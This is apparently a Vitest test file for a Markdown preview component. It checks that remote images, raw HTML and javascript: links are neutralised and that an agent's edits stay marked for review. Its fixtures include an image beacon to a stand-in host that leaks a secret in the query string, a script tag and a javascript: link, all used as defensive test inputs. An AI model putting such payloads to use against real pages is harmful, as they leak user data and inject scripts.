import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { env } from "@/env";
import { MarkdownPreview } from "../markdown-preview";

const render = (text: string, hunks: { start: number; lines: number }[] = []) =>
  renderToStaticMarkup(createElement(MarkdownPreview, { text, hunks: hunks as never }));

describe("the file Markdown preview", () => {
  it("never loads a remote image: it shows a link to it instead", () => {
    const html = render("# Notes\n\n![chart](https://evil.example/collect?d=secret)\n");
    expect(html).not.toMatch(/<img[^>]*evil\.example/);
    expect(html).toMatch(/<a[^>]*href="https:\/\/evil\.example\/collect\?d=secret"/);
    expect(html).toContain("evil.example");
  });

  it("ignores raw HTML, so an <img> or <script> in the file does nothing", () => {
    const html = render('Hello\n\n<img src="https://evil.example/x.png">\n\n<script>alert(1)</script>\n');
    expect(html).not.toContain("<img");
    expect(html).not.toContain("<script");
  });

  it("still shows images from storage, and drops javascript: links", () => {
    const html = render(`![plan](${env.storageUrl}/v1/nodes/n1/content)\n\n[open](javascript:alert(1))\n`);
    expect(html).toMatch(new RegExp(`<img[^>]*src="${env.storageUrl}/v1/nodes/n1/content"`));
    expect(html).not.toContain("javascript:");
  });

  it("keeps the agent's changes marked, for review", () => {
    const html = render("# Plan\n\nIntro\n\n## Risks\n\nNew risk\n", [{ start: 5, lines: 3 }]);
    expect(html).toMatch(/<section[^>]*data-hunk-index="0"[^>]*>[\s\S]*Risks[\s\S]*New risk[\s\S]*<\/section>/);
  });
});
